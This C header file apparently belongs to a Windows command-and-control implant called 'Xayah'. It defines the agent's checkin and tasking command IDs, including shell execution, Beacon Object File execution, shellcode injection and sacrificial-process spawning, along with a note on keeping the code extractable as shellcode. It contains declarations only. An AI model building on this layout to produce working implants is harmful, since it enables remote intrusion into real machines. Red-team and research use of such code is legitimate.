#ifndef XAYAH_TASKS_H
#define XAYAH_TASKS_H

#include <windows.h>
#include <Macros.h>
#include <Package.h>

/* ------------------------------------------------------------------ */
/* Command identifiers                                                 */
/* ------------------------------------------------------------------ */

/* Uplink (agent -> handler) */
#define XAYAH_CMD_CHECKIN   0x100
#define XAYAH_CMD_TASKGET   0x101
#define XAYAH_CMD_TASKNOP   0x102
#define XAYAH_CMD_OUTPUT    0x103

/* Downlink (handler -> agent) */
#define XAYAH_CMD_SLEEP     0x200
#define XAYAH_CMD_SHELLEX   0x201
#define XAYAH_CMD_EXIT      0x202
#define XAYAH_CMD_SHELL     0x203  /* Execute a shell command (cmd.exe /c) */
#define XAYAH_CMD_INLINE_EXECUTE 0x204  /* Execute a Beacon Object File (COFF) */
#define XAYAH_CMD_SHELLCODE_LOAD   0x205  /* Load inject/spawn technique PIC */
#define XAYAH_CMD_SHELLCODE_INJECT 0x206  /* Inject shellcode via loaded/builtin technique */
#define XAYAH_CMD_SHELLCODE_SPAWN  0x207  /* Spawn sacrificial process + inject */
#define XAYAH_CMD_PWD              0x208
#define XAYAH_CMD_CD               0x209
#define XAYAH_CMD_LS               0x20a
#define XAYAH_CMD_CAT              0x20b

/* ------------------------------------------------------------------ */
/* Metadata flags                                                      */
/* ------------------------------------------------------------------ */

#define XAYAH_FLAG_ARCH64   0x01
#define XAYAH_FLAG_ARCH86   0x02
#define XAYAH_FLAG_ELEVATED 0x10

/* ------------------------------------------------------------------ */
/* Console output types (callback)                                     */
/* ------------------------------------------------------------------ */

#define XAYAH_CB_GOOD   0x90
#define XAYAH_CB_INFO   0x91
#define XAYAH_CB_ERROR  0x92

/* ------------------------------------------------------------------ */
/* Registered task structure                                           */
/* ------------------------------------------------------------------ */

typedef VOID (*XTASK_FUNC)( PXPARSER Parser );

typedef struct _XTASK {
    UINT32     ID;
    XTASK_FUNC Task;
} XTASK, *PXTASK;

/*
 * TASK_COUNTER: local variable (NOT static) to avoid .bss.
 * A static variable would land in .bss which is not included in the
 * extracted shellcode -> invalid reference -> crash.
 */
#define TASK_COUNTER    INT __task_idx = 0;
#define TASK_ADD( id, fn ) \
    Instance->Tasks[ __task_idx ].ID   = (id); \
    Instance->Tasks[ __task_idx ].Task = (XTASK_FUNC)(fn); \
    __task_idx++;

/* ------------------------------------------------------------------ */
/* Task handler declarations                                           */
/* ------------------------------------------------------------------ */

VOID TaskCheckin( PXPARSER Parser );
VOID TaskSleep(   PXPARSER Parser );
VOID TaskShellEx( PXPARSER Parser );
VOID TaskShell(   PXPARSER Parser );
VOID TaskExit(    PXPARSER Parser );
VOID TaskInlineExecute( PXPARSER Parser );
VOID TaskShellcodeLoad( PXPARSER Parser );
VOID TaskShellcodeInject( PXPARSER Parser );
VOID TaskShellcodeSpawn( PXPARSER Parser );
VOID TaskPwd( PXPARSER Parser );
VOID TaskCd( PXPARSER Parser );
VOID TaskLs( PXPARSER Parser );
VOID TaskCat( PXPARSER Parser );

/* Send console output to the handler */
VOID TransmitOutput( INT Type, PCHAR Data, INT Length );
VOID TransmitPrintf( INT Type, PCHAR Format, ... );

#endif /* XAYAH_TASKS_H */
